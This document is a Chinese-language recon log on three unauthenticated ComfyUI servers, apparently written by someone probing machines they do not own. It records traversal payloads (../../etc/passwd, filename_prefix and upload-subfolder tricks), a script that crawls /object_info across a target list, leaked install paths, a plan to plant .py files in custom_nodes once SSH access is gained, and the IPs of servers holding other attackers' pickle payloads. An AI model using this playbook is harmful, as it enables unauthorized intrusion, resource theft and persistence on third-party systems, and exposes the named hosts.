# ComfyUI 面逐项实测（2026-11）

所有测试对象：3 台无鉴权 ComfyUI（RTX 3090 / Tesla T4 / L4）。

---

## 1. 唯一入口：/system_stats

```
GET /system_stats  → 200
{"system":{"os":"posix","ram_total":67322544128,"comfyui_version":"0.3.10",
           "python_version":"3.12.7","pytorch_version":"2.5.1+cu124"},
 "devices":[{"name":"cuda:0 NVIDIA GeForce RTX 3090","vram_total":25848651776}]}
```
- `devices` 为空数组 `[]` → 该实例跑 CPU 模式（不是真 GPU）
- `devices[].name` 直接给出卡型；`vram_total` 字节单位
- 三个老版本（0.2.7 / 0.15.0 / 0.16.4）字段一致
- 403/401/404 → 加了反代鉴权或不是 ComfyUI

## 2. 工作流执行

```
POST /prompt {"prompt": <workflow>, "client_id": "<uuid>"}
 → 200 {"prompt_id":"...","number":1,"node_errors":{}}
GET /history/<prompt_id> → {"status":{"status_str":"success","completed":true},
                            "outputs":{"9":{"images":[{"filename":"ComfyUI_xxx.png","type":"output"}]}}}
```
- 0.2.7（PT 2.5.1+cu124）：空工作流 `{"prompt":{}}` 也返回 200（不校验 no_outputs）
- 0.15.0 / 0.16.4：空工作流 400 `prompt_no_outputs`
- 标准 SD1.5 模型（v1-5-pruned-emaonly.ckpt / dreamshaper_8.safetensors）：64×64 1step 约 2 秒
- 非标准模型（czgate_*.ckpt / m*.pkl）：`status_str: error`，`execution_error` 里可见完整文件路径
- `/queue` 返回 `{"queue_running":[],"queue_pending":[]}`，可判断是否有人在跑

## 3. 写文件面：全封（逐项）

### 3.1 filename_prefix 穿越

| 节点 | 请求 | 结果 |
|---|---|---|
| SaveImage | `filename_prefix=../input/travtest` | 新版：`ERROR: Saving image outside the output folder is not allowed. full_output_folder: /opt/comfyui/input, output_dir: /opt/comfyui/output, commonpath: /opt/comfyui` |
| SaveLatent | `filename_prefix=../../tmp/travlatent` | 报错同上，`full_output_folder: /opt/tmp, commonpath: /opt` |
| SaveImage (0.2.7) | `filename_prefix=../input/trav3090` | 不报错，但 outputs 的 filename 被重置为 `ComfyUI_<prompt_id>.png` |
| CheckpointSave | `filename_prefix=../../../tmp/huntpwn` | `execution_error`（模型加载失败，与穿越无关） |

校验逻辑（从报错反推）：`commonpath([full_output_folder, output_dir]).startswith(output_dir)` 不成立就抛异常。
路径穿越本身被解析了（full_output_folder 确实变成了 /opt/...），只是被 commonpath 拦。

### 3.2 /upload/image

```
POST multipart: image=@file, filename=../../models/checkpoints/pwn.txt
 → 200 {"name":"upload_<hash>.png","subfolder":"","type":"input"}   # 文件被重命名
POST 带 subfolder=..%2F..%2Fmodels%2Fcheckpoints
 → 200 {"name":"pwn_test2.txt","subfolder":"..%2F..%2Fmodels%2Fcheckpoints"}  # 只是回显
验证：/object_info 的 ckpt 列表不变；/view?filename=pwn_test2.txt&type=input → 404
```

### 3.3 /view 穿越

```
GET /view?filename=../../../../etc/passwd&type=output
 → 200 image/png，body 固定 108 字节（空 PNG fallback）
换任意深度（../、../../../../../、%2e%2e%2f 编码）结果一致
```

### 3.4 ComfyUI-Manager

```
/manager/version 404   /customnode/getlist 404   /manager/queue/status 404   /api/manager/version 404
/extensions 200 → ["/extensions/core/groupNodeManage.js", ...]  # 只说明是标准 ComfyUI
```

## 4. 节点面排查方法

```python
import requests, json
s = requests.Session(); s.verify = False
for u in targets:
    oi = s.get(u + '/object_info', timeout=20).json()
    json.dump(oi, open(f'{u.split("//")[1].replace(":","_")}_nodes.json', 'w'))
```
- object_info 体积：最小安装（0.2.7）2.3KB / 8 节点；业务机 659~768 节点 / 1MB+
- 危险参数筛：输入参数名含 path/dir/file/filename/output/save/write/cmd/exec/shell/url
  - 实测 768 节点里 255 个命中，绝大多数是误报（clip / filename_prefix / strength_clip）
  - 真正有写的：`SaveImage` / `SaveLatent` / `CheckpointSave` / `CLIPSave` / `ModelSave` / `VAESave` / `SaveSVGNode` / `SaveImageDataSetToFolder` —— 都受 commonpath 约束
- URL 类节点：`DownloadAndLoadHy3DDelightModel` / `DownloadAndLoadHy3DPaintModel` 的参数只有 model 下拉（URL 硬编码在节点代码里，指向 HuggingFace），**不是 SSRF**
- `WebcamCapture` 读本地摄像头，不是 SSRF
- `LtxvApiTextToVideo` / `WanTextToImageApi` 的 auth_token 在 hidden 字段，不是任意 URL

## 5. 部署路径泄露

非标准模型加载失败时 `execution_error.exception_message` 泄露：
```
 /opt/comfyui/input
output_dir:        /opt/comfyui/output
commonpath:        /opt/comfyui
```
→ 容器化部署根目录 /opt/comfyui，若拿到 SSH/Jupyter 直接去 /opt/comfyui/custom_nodes/ 写 .py。

## 6. 争夺机痕迹（重要）

同一批 ComfyUI 的 models/checkpoints 列表：
```
L4  (18.153.83.251): m2792d5ba.pkl  m54bfa65d.pkl  p251rce.pkl
T4  (137.117.56.150): i93376_evil.ckpt  i5101probe.safetensors
                      czgate_3ecb6b95.ckpt  czpay_50e35a31.ckpt
                      in_*.ckpt × 15  m*.pkl × 4  po7k69d4.ckpt  k508188.ckpt
```
- `*rce.pkl` / `*evil.ckpt` / `*probe.safetensors` = 其他攻击者上传的 pickle payload
- **绝对不要加载**：torch.load 会执行对方的 `__reduce__`，等于把 shell 递给别人
- 业务词模型名（czpay/czgate）= 该机是真实业务机，价值高于玩具机
- 这些 .pkl 不是走 /upload/image 或 filename_prefix 进来的（两条路实测都不通），怀疑同机 SSH / 第三方节点 / 运维通道

## 7. 其它端点速查

| 端点 | 用途 |
|---|---|
| `/object_info` | 全部节点定义 + 模型/ckpt 下拉列表（同时是资产清单） |
| `/queue` | 运行中/排队任务 |
| `/history` | 历史执行记录（有内容 = 真在被人用） |
| `/extensions` | 前端扩展 js 列表 |
| `/upload/image` | 图片上传（文件名消毒） |
| `/view` | 读 output/input/temp 文件（穿越已封） |
| `/prompt` | 提交工作流（无鉴权时直接可跑） |
